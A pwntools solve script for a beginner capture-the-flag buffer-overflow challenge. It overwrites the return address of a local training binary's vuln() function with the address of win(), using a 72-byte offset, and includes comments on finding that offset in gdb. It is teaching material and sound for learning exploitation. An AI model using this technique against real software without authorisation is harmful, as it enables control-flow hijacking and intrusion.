#!/usr/bin/env python3
"""
solve.py — Challenge 01: Classic Buffer Overflow
Technique: Overwrite return address of vuln() with address of win()
"""

from pwn import *

# ── Setup ──────────────────────────────────────────────────────────────────
BINARY = './vuln'
elf    = ELF(BINARY, checksec=False)
context.binary    = elf
context.log_level = 'info'

# ── Key addresses ──────────────────────────────────────────────────────────
win_addr = elf.sym['win']
log.info(f"win()  @ {hex(win_addr)}")

# ── Find offset ────────────────────────────────────────────────────────────
# Buffer is 64 bytes, saved RBP is 8 bytes → offset to RIP = 72
# Verify: gdb ./vuln → r <<< $(python3 -c "from pwn import *; print(cyclic(200).decode())")
#         Then: x/gx $rsp  (look for cyclic pattern) → cyclic_find(value)
OFFSET = 72

# ── Build payload ──────────────────────────────────────────────────────────
payload  = b'A' * OFFSET        # Padding to fill buf + saved RBP
payload += p64(win_addr)        # Overwrite RIP with win()

log.info(f"Payload: {OFFSET} bytes padding + p64(win)")
log.info(f"Payload length: {len(payload)}")

# ── Launch ─────────────────────────────────────────────────────────────────
p = process(BINARY)
p.recvuntil(b'Enter input: ')
p.sendline(payload)

output = p.recvall()
log.success(output.decode())
